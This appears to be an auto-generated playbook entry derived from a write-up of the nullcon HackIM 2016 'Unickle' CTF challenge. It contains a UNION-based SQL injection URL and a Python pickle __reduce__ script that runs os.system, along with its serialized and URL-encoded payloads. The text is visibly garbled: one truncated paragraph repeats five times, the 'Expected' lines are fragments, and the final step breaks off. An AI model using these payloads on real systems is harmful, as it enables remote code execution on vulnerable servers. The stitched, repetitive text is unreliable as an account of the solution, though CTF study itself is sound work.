# nullcon HackIM : Unickle

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-CFBD7263EE02C35F`
> Repository: ctfs/write-ups-2016
> Original path: nullcon-hackim-2016/web/unickle-200/README.md
> Source: https://github.com/ctfs/write-ups-2016/blob/c7fa308d7bec1c276edaed93905e8605ed199aaf/nullcon-hackim-2016/web/unickle-200/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** Nullcon Hackim 2016
**Difficulty:** 

## Description

by d1rt Immediately on visiting the target URL you're greeted with a list of "objects", each has an id. http://{target_ip}/?cat=1 The cat param is a sql injection opportunity http://{target_ip}/?cat=1//or//1=1//union//all//select//1,2,3,4-- This injection leads to a Python error being printed on the final row of the output table in the 3rd field. 1 2 'int' object has no attribute 'encode' 4 This means we now control a payload that is being passed to Python for execution, based on the output of other fields and hints in intro, it's a Python object injection flaw. Now we craft our injected object. Confirm it works Not sqli friend, need to change out those new lines Now use it in the injectio

## Concept

by d1rt Immediately on visiting the target URL you're greeted with a list of "objects", each has an id. http://{target_ip}/?cat=1 The cat param is a sql injection opportunity http://{target_ip}/?cat=1//or//1=1//union//all//select//1,2,3,4-- This injection leads to a Python error being printed on the final row of the output table in the 3rd field. 1 2 'int' object has no attribute 'encode' 4 This means we now control a payload that is being passed to Python for execution, based on the output of other fields and hints in intro, it's a Python object injection flaw. Now we craft our injected object. Confirm it works Not sqli friend, need to change out those new lines Now use it in the injectio

## Objective

Reproduce the documented solution for nullcon HackIM : Unickle and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Write-up
- Write-up (command 2)
- Write-up (command 3)

## Tools

netcat, python

## Phases

### analysis: Write-up

by d1rt Immediately on visiting the target URL you're greeted with a list of "objects", each has an id. http://{target_ip}/?cat=1 The cat param is a sql injection opportunity http://{target_ip}/?cat=1//or//1=1//union//all//select//1,2,3,4-- This injection leads to a Python error being printed on the final row of the output table in the 3rd field. 1 2 'int' object has no attribute 'encode' 4 This means we now control a payload that is being passed to Python for execution, based on the output of

```text
#!/usr/bin/python2

import pickle
import os

class Inject(object):
    def __reduce__(self):
        return (os.system, ('/bin/ls',))

print pickle.dumps(Inject())
```

**Expected:** output table in the 3rd field.

### analysis: Write-up (command 2)

by d1rt Immediately on visiting the target URL you're greeted with a list of "objects", each has an id. http://{target_ip}/?cat=1 The cat param is a sql injection opportunity http://{target_ip}/?cat=1//or//1=1//union//all//select//1,2,3,4-- This injection leads to a Python error being printed on the final row of the output table in the 3rd field. 1 2 'int' object has no attribute 'encode' 4 This means we now control a payload that is being passed to Python for execution, based on the output of

```bash
./makepickle.py
cposix
system
p0
(S'/bin/ls'
p1
tp2
Rp3
.
```

**Expected:** output table in the 3rd field.

### analysis: Write-up (command 3)

by d1rt Immediately on visiting the target URL you're greeted with a list of "objects", each has an id. http://{target_ip}/?cat=1 The cat param is a sql injection opportunity http://{target_ip}/?cat=1//or//1=1//union//all//select//1,2,3,4-- This injection leads to a Python error being printed on the final row of the output table in the 3rd field. 1 2 'int' object has no attribute 'encode' 4 This means we now control a payload that is being passed to Python for execution, based on the output of

```bash
./makepickle.py | awk '{printf $1"%0a"}'
cposix%0asystem%0ap0%0a(S'/bin/ls'%0ap1%0atp2%0aRp3%0a.%0a
```

**Expected:** output table in the 3rd field.

## Source

- Repository: `ctfs/write-ups-2016`
- Path: `nullcon-hackim-2016/web/unickle-200/README.md`
- Commit: `c7fa308d7bec1c276edaed93905e8605ed199aaf`
- URL: https://github.com/ctfs/write-ups-2016/blob/c7fa308d7bec1c276edaed93905e8605ed199aaf/nullcon-hackim-2016/web/unickle-200/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
